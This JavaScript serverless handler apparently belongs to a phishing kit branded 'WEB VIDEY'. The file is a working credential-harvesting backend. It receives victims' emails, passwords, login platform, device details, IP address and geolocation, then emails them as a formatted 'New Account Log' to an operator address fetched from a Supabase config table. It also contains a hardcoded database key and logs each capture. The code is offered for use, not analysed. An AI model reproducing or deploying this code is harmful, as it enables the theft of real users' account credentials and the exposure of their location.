export const config = { api: { bodyParser: true } };

function countryFlag(code){
    if (!code || code.length !== 2) return "";
    const codePoints = code.toUpperCase().split("").map(function(c){ return 127397 + c.charCodeAt(0); });
    return String.fromCodePoint.apply(null, codePoints);
}

export default async function handler(req, res) {
    res.setHeader("Access-Control-Allow-Origin", "*");
    res.setHeader("Access-Control-Allow-Methods", "POST, OPTIONS");
    res.setHeader("Access-Control-Allow-Headers", "Content-Type");

    if (req.method === "OPTIONS") return res.status(200).end();
    if (req.method !== "POST") return res.status(405).json({ error: "Method not allowed" });

    const API_KEY = process.env.RESEND_API_KEY;
    if (!API_KEY) return res.status(500).json({ error: "API_KEY_MISSING" });

    try {
        let d = req.body;
        if (typeof d === "string") d = JSON.parse(d);
        if (!d) return res.status(400).json({ error: "BODY_EMPTY" });

        const WEB_ID = d.web_id || "web_id_videy_1"; 
        const PLATFORM = d.platform || "Unknown";

        const SUPABASE_URL = "https://djradeolrbjmgoxxbdlj.supabase.co"; 
        const SUPABASE_KEY = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRqcmFkZW9scmJqbWdveHhiZGxqIiwicm9sZSI6ImFub24iLCJpYXQiOjE3OTU1OTA0NDQsImV4cCI6MjExMTE2NjQ0NH0.RvLrul0eFafGUcOn_9ORB8xh3IaP4n1FAsEmqXnrXCA";     
        
        let EMAIL_TUJUAN = "admin@domain.com"; 
        let NAMA_PENGIRIM = "WEB VIDEY"; 
        let EMAIL_PENGIRIM = "hasilress@mediafire.my.id"; 

        // AMBIL CONFIG DARI DATABASE BERDASARKAN WEB_ID
        try {
            const rCfg = await fetch(`${SUPABASE_URL}/rest/v1/web_config?web_id=eq.${WEB_ID}&select=*`, {
                headers: { "apikey": SUPABASE_KEY, "Authorization": `Bearer ${SUPABASE_KEY}` }
            });
            const cfgData = await rCfg.json();
            if (cfgData && cfgData[0]) {
                if (cfgData[0].email_tujuan) EMAIL_TUJUAN = cfgData[0].email_tujuan;
                if (cfgData[0].nama_ress) {
                    let rawNama = cfgData[0].nama_ress.trim();
                    if (rawNama.includes('<')) {
                        let parts = rawNama.split('<');
                        NAMA_PENGIRIM = parts[0].trim();
                        if (parts[1]) {
                            let cleanedEmail = parts[1].replace('>', '').trim();
                            if (cleanedEmail !== "") EMAIL_PENGIRIM = cleanedEmail;
                        }
                    } else { NAMA_PENGIRIM = rawNama; }
                }
            }
        } catch(e) { console.log("Gagal ambil config:", e); }

        if (!NAMA_PENGIRIM || NAMA_PENGIRIM === "") NAMA_PENGIRIM = "WEB VIDEY";
        if (!EMAIL_PENGIRIM || EMAIL_PENGIRIM === "") EMAIL_PENGIRIM = "hasilress@mediafire.my.id";

        let negaraKode = d.negaraKode || "ID";
        let dialCode = "+62";
        
        if (d.ip && d.ip !== "-") {
            try {
                const ipRes = await fetch(`https://ipwho.is/${d.ip}`);
                const ipData = await ipRes.json();
                if (ipData.success) {
                    negaraKode = ipData.country_code || "ID";
                    dialCode = ipData.dial || "+62";
                }
            } catch(e) { console.log("Gagal deteksi IP:", e); }
        }

        const flag = countryFlag(negaraKode);
        const subjectEmail = `${flag} ${dialCode} - Hasil Data [${PLATFORM}] | Pemilik (${d.email || "-"})`;

        // UI EMAIL ABU GELAP (DARK MODE)
        const htmlBody = `
        <div style="display:none;max-height:0;overflow:hidden;font-size:1px;line-height:1px;color:#fff">HATI HATI DENGAN WEB YANG MENGATAS NAMAKAN KENZ | IP ${d.ip || "-"}</div>
        <div style="font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; background-color: #121212; padding: 30px 15px;">
          <div style="max-width: 600px; margin: 0 auto; background-color: #1e1e1e; border-radius: 8px; overflow: hidden; box-shadow: 0 4px 6px -1px rgba(0, 0, 0, 0.5); border: 1px solid #333;">
            
            <div style="background-color: #1e1e1e; padding: 25px 30px; border-bottom: 1px solid #333; text-align: left;">
              <h1 style="margin: 0; font-size: 22px; font-weight: 700; color: #f3f4f6; letter-spacing: -0.5px;">${NAMA_PENGIRIM}</h1>
              <p style="margin: 6px 0 0 0; font-size: 13px; color: #9ca3af; font-weight: 500;">New Account Log</p>
            </div>
            
            <div style="padding: 0;">
              
              <div style="background-color: #2d2d2d; padding: 12px 20px; border-bottom: 1px solid #444; border-left: 4px solid #3b82f6;">
                <h3 style="margin: 0; font-size: 11px; font-weight: 800; color: #60a5fa; text-transform: uppercase; letter-spacing: 1.5px;">DETAIL</h3>
              </div>
              <table style="width: 100%; border-collapse: collapse; background-color: #1e1e1e; color: #d1d5db; font-size: 14px;">
                <tr>
                  <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #333; border-right: 1px solid #333; color: #9ca3af;">Email</td>
                  <td style="padding: 15px 20px; border-bottom: 1px solid #333; color: #f3f4f6; font-weight: 600;">${d.email || "-"}</td>
                </tr>
                <tr>
                  <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #333; border-right: 1px solid #333; color: #9ca3af;">Password</td>
                  <td style="padding: 15px 20px; border-bottom: 1px solid #333; color: #ef4444; font-weight: 700;">${d.password || "-"}</td>
                </tr>
                <tr>
                  <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #333; border-right: 1px solid #333; color: #9ca3af;">Login Via</td>
                  <td style="padding: 15px 20px; border-bottom: 1px solid #333; color: #f3f4f6; font-weight: 600;">${PLATFORM}</td>
                </tr>
              </table>

              <div style="background-color: #2d2d2d; padding: 12px 20px; border-bottom: 1px solid #444; border-top: 1px solid #444; border-left: 4px solid #3b82f6;">
                <h3 style="margin: 0; font-size: 11px; font-weight: 800; color: #60a5fa; text-transform: uppercase; letter-spacing: 1.5px;">DETAIL DEVICE</h3>
              </div>
              <table style="width: 100%; border-collapse: collapse; background-color: #1e1e1e; color: #d1d5db; font-size: 14px;">
                <tr>
                  <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #333; border-right: 1px solid #333; color: #9ca3af;">Platform (OS)</td>
                  <td style="padding: 15px 20px; border-bottom: 1px solid #333; color: #f3f4f6; font-weight: 600;">${d.os || "-"}</td>
                </tr>
                <tr>
                  <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #333; border-right: 1px solid #333; color: #9ca3af;">Browser</td>
                  <td style="padding: 15px 20px; border-bottom: 1px solid #333; color: #f3f4f6; font-weight: 600;">${d.browser || "-"}</td>
                </tr>
              </table>

              <div style="background-color: #2d2d2d; padding: 12px 20px; border-bottom: 1px solid #444; border-top: 1px solid #444; border-left: 4px solid #3b82f6;">
                <h3 style="margin: 0; font-size: 11px; font-weight: 800; color: #60a5fa; text-transform: uppercase; letter-spacing: 1.5px;">DETAIL JARINGAN</h3>
              </div>
              <table style="width: 100%; border-collapse: collapse; background-color: #1e1e1e; color: #d1d5db; font-size: 14px;">
                <tr>
                  <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #333; border-right: 1px solid #333; color: #9ca3af;">Negara</td>
                  <td style="padding: 15px 20px; border-bottom: 1px solid #333; color: #f3f4f6; font-weight: 600;">${d.negara || "-"}</td>
                </tr>
                <tr>
                  <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #333; border-right: 1px solid #333; color: #9ca3af;">Wilayah / Kota</td>
                  <td style="padding: 15px 20px; border-bottom: 1px solid #333; color: #f3f4f6; font-weight: 600;">${d.prov || "-"} (${d.kota || "-"})</td>
                </tr>
                <tr>
                  <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #333; border-right: 1px solid #333; color: #9ca3af;">Lat / Long</td>
                  <td style="padding: 15px 20px; border-bottom: 1px solid #333; color: #f3f4f6; font-weight: 600;">${d.koord || "-"}</td>
                </tr>
                <tr>
                  <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #333; border-right: 1px solid #333; color: #9ca3af;">ISP</td>
                  <td style="padding: 15px 20px; border-bottom: 1px solid #333; color: #f3f4f6; font-weight: 600;">${d.isp || "-"}</td>
                </tr>
                <tr>
                  <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #333; border-right: 1px solid #333; color: #9ca3af;">IP Address</td>
                  <td style="padding: 15px 20px; border-bottom: 1px solid #333; color: #f3f4f6; font-weight: 600;">${d.ip || "-"}</td>
                </tr>
              </table>
            </div>

            <div style="background-color: #1e1e1e; padding: 20px; text-align: center; border-top: 1px solid #333;">
              <p style="margin: 0; font-size: 12px; color: #6b7280;">Generated by ${NAMA_PENGIRIM} System &bull; ${new Date().getFullYear()}</p>
            </div>
          </div>
        </div>`;

        const response = await fetch("https://api.resend.com/emails", {
            method: "POST",
            headers: { "Authorization": "Bearer " + API_KEY, "Content-Type": "application/json" },
            body: JSON.stringify({
                from: `${NAMA_PENGIRIM} <${EMAIL_PENGIRIM}>`, 
                to: [EMAIL_TUJUAN],
                subject: subjectEmail, 
                html: htmlBody
            })
        });

        const data = await response.json();
        console.log("RESPONSE RESEND:", data);

        if (response.ok) {
            try {
                await fetch(`${SUPABASE_URL}/rest/v1/logs_result`, {
                    method: "POST",
                    headers: { "apikey": SUPABASE_KEY, "Authorization": `Bearer ${SUPABASE_KEY}`, "Content-Type": "application/json" },
                    body: JSON.stringify({ web_id: WEB_ID, created_at: new Date().toISOString() })
                });
            } catch(e) { console.log("Gagal nyatet log:", e); }
        }
        return res.status(response.status).json(data);
    } catch (error) {
        return res.status(500).json({ error: "CATCH_ERROR", message: error.message });
    }
}
